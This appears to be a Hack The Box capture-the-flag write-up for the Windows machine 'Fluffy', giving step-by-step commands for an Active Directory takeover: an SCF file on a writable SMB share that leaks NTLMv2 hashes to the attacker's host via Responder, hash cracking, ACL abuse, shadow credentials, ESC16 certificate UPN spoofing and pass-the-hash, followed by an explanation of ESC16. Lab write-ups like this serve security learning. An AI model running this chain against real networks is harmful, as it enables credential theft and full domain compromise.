---
layout: writeup
title: "Fluffy"
subtitle: "How a writable share and weak identity controls exposed a Windows domain."
description: "A Hack The Box case study on SMB credential exposure, excessive Active Directory permissions, and certificate mapping in AD CS."
permalink: /writeups/fluffy/
date: 2026-12-05
platform: Hack The Box
os: Windows
tags: [Active Directory, AD CS, SMB]
---

## Starting point

Fluffy begins with provided credentials [Assumed Breach] 


```bash
 j.fleischman / J0elTHEM4n1990!
```

We will start with nmap 

```bash
$ nmap -sC -sV -oA nmap/scan <MAHINE IP>

  53/tcp open domain Simple DNS Plus
  80/tcp open http Microsoft IIS httpd 10.0
  88/tcp open kerberos-sec Microsoft Windows Kerberos
  445/tcp open microsoft-ds?
  636/tcp open ssl/ldap Microsoft Windows Active Directory LDAP [fluffy.htb] [DC01.fluffy.htb]
  5985/tcp open http Microsoft HTTPAPI httpd 2.0

```

## 1. NTLMv2 Capture — SCF File via Writable SMB Share

```bash
# Start Responder
sudo responder -I tun0 -wv

# Create SCF file
cat > @steal.scf << 'EOF'
[Shell]
Command=2
IconFile=\\<YOUR_TUN0_IP>\share\icon.ico
[Taskbar]
Command=ToggleDesktop
EOF

# Upload to IT share
smbclient //10.129.8.202/IT -U 'fluffy.htb/j.fleischman%<password>'
smb: \> put @steal.scf

# Crack captured NTLMv2 hash
hashcat -m 5600 hash.txt /usr/share/wordlists/rockyou.txt
```

**Result:** `p.agila:prometheusx-303`

---

## 2. ACL Abuse — GenericWrite on Service Accounts Group

```bash
# p.agila has GenericWrite over Service Accounts group
# Add j.fleischman as member
net rpc group addmem "Service Accounts" "j.fleischman" -U "fluffy.htb"/"p.agila"%"prometheusx-303" -S "DC01.fluffy.htb"

# Verify membership
net rpc group members "Service Accounts" -U "fluffy.htb"/"p.agila"%"prometheusx-303" -S "DC01.fluffy.htb"
```

**Result:** `j.fleischman` now member of `Service Accounts`
**Why it matters:** Service Accounts group has `GenericWrite` over `ca_svc`

---

## 3. Shadow Credentials Attack — ca_svc

```bash
# Service Accounts has GenericWrite over ca_svc
# certipy shadow auto handles full chain
certipy shadow auto -u j.fleischman@fluffy.htb -p 'J0elTHEM4n1990!' -account ca_svc -dc-ip 10.129.8.202
```

**Result:**
- `ca_svc` NT hash: `ca0f4f9e9eb8a092addf53bb03fc98c8`
- TGT saved to: `ca_svc.ccache`

---

## 4. ADCS Enumeration

```bash
certipy-ad find -u ca_svc@fluffy.htb -hashes :ca0f4f9e9eb8a092addf53bb03fc98c8 -dc-ip 10.129.8.202 -vulnerable -stdout
```

**Findings:**
- CA Name: `fluffy-DC01-CA`
- CA Host: `DC01.fluffy.htb`
- Vulnerability: **ESC16** — UPN spoofing via certificate enrollment
- Web Enrollment: Disabled (must use RPC)

---

## 5. ESC16 — UPN Spoofing to Administrator

> [!warning] Critical Step
> You MUST restore ca_svc's UPN before running `certipy auth`.
> If ca_svc still has `administrator@fluffy.htb` as UPN when you auth,
> the KDC finds two accounts with the same UPN and throws a mismatch error.

```bash
# Step 1 — Spoof ca_svc UPN to administrator
certipy-ad account -u 'ca_svc@fluffy.htb' -hashes :ca0f4f9e9eb8a092addf53bb03fc98c8 -dc-ip 10.129.8.202 -user 'ca_svc' -upn 'administrator@fluffy.htb' update

# Step 2 — Request cert as ca_svc (SAN embeds administrator@fluffy.htb)
export KRB5CCNAME=ca_svc.ccache
certipy-ad req -u 'ca_svc@fluffy.htb' -hashes :ca0f4f9e9eb8a092addf53bb03fc98c8 -dc-ip 10.129.8.202 -target DC01.fluffy.htb -ca 'fluffy-DC01-CA' -template 'User' -k

# Step 3 — RESTORE UPN (do this before auth!)
certipy-ad account -u 'ca_svc@fluffy.htb' hashes :ca0f4f9e9eb8a092addf53bb03fc98c8 -dc-ip 10.129.8.202 user 'ca_svc' -upn 'ca_svc@fluffy.htb' update

# Step 4 — Authenticate with cert to get Administrator NT hash
certipy-ad auth -pfx administrator.pfx -dc-ip 10.129.8.202 -username administrator -domain fluffy.htb
```

**Result:** `administrator` NT hash

---

## 7. Domain Admin — PTH

```bash
# WinRM
evil-winrm -i 10.129.8.202 -u administrator -H <NTHASH>

# PSExec
impacket-psexec administrator@10.129.8.202 -hashes :<NTHASH>
```

---

## Attack Path

```
j.fleischman (initial creds)
        │
        │  Writable IT share → SCF file → Responder
        ▼
p.agila : prometheusx-303
        │
        │  GenericWrite on Service Accounts group
        ▼
j.fleischman ∈ Service Accounts
        │
        │  GenericWrite on ca_svc → Shadow Credentials (pywhisker/certipy)
        ▼
ca_svc NT hash: ca0f4f9e9eb8a092addf53bb03fc98c8
        │
        │  ESC16 — UPN spoofing via ADCS cert enrollment
        ▼
administrator.pfx (SAN: administrator@fluffy.htb)
        │
        │  certipy auth → PKINIT
        ▼
Administrator NT hash
```

---

## Key Lessons

> Always restore the spoofed account's UPN **before** running `certipy auth`.
> The KDC cannot resolve a cert to a user if two accounts share the same UPN.


## What is ESC16?

ESC16 is an Active Directory Certificate Services (AD CS) misconfiguration where a certificate authority (CA) disables the SID security extension for every certificate it issues. That extension normally carries the security identifier (SID) of the AD account the certificate was issued to. A domain controller can use it to verify which account is signing in


## What can it do?

ESC16 refers to a configuration flaw in Active Directory Certificate Services (AD CS) where the Certificate Authority (CA) is set to omit the szOID_NTDS_CA_SECURITY_EXT extension (OID: 1.3.6.1.4.1.311.25.2) from all issued certificates. This extension, introduced in recent Windows updates, plays a crucial role in securely binding certificates to user or computer accounts through their unique Security Identifiers (SIDs).

The misconfiguration occurs when this OID is added to the CA’s DisableExtensionList registry key, located at:

```
HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services\CertSvc\Configuration\<CA-Name>\PolicyModules\<PolicyModuleName>
```

When configured this way, the CA issues certificates without embedding the SID-based security extension. As a result, all templates published by this CA behave as though they explicitly disable the use of secure SID mappings, significantly weakening certificate-based authentication.

If Domain Controllers are not enforcing strict certificate mapping — specifically, if the StrongCertificateBindingEnforcement registry value is not set to 2 (Full Enforcement mode)—they fall back to older, less secure mapping techniques. These methods often rely on values like the User Principal Name (UPN) or DNS name found in the Subject Alternative Name (SAN) field of the certificate.

This weakened validation process creates an attack path where a low-privileged user can request a certificate impersonating a privileged account, bypassing SID-based verification and potentially escalating privileges within the Active Directory environment.

Understanding szOID_NTDS_CA_SECURITY_EXT (OID: 1.3.6.1.4.1.311.25.2)

The szOID_NTDS_CA_SECURITY_EXT extension (OID: 1.3.6.1.4.1.311.25.2) is a security feature used in Active Directory Certificate Services (AD CS). Internally referenced as szOID_NTDS_CA_SECURITY_EXT<12>, this extension is designed to embed the objectSid of the associated Active Directory object into the certificate being issued.

This extension is only considered by the Certificate Authority (CA) if the certificate template has the CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT flag enabled. It allows the CA to construct subject information for a certificate using data tied directly to an AD object, ensuring stronger identity binding.

Understanding StrongCertificateBindingEnforcement and Its Impact When Not Configured

The StrongCertificateBindingEnforcement registry setting governs how strictly a domain controller validates the binding between a certificate and its associated Active Directory object during authentication. This mechanism is crucial for mitigating certificate-based impersonation attacks, particularly in environments impacted by misconfigurations like ESC16.


Modes of Enforcement

Compatibility Mode (default until February 2025)
When the May 10, 2022 security update is installed, domain controllers operate in Compatibility mode by default. In this mode, they continue to accept weaker, legacy certificate mappings — such as relying on the User Principal Name (UPN) or DNS name in the Subject Alternative Name — even if strong certificate mapping data is missing.


Full Enforcement Mode (starting February 2025)
Beginning February 2025, domain controllers will default to Full Enforcement mode if the StrongCertificateBindingEnforcementregistry key is not explicitly configured. In this mode, only certificates containing valid strong mapping attributes will be accepted for authentication. If a certificate lacks the required attributes, authentication will be denied.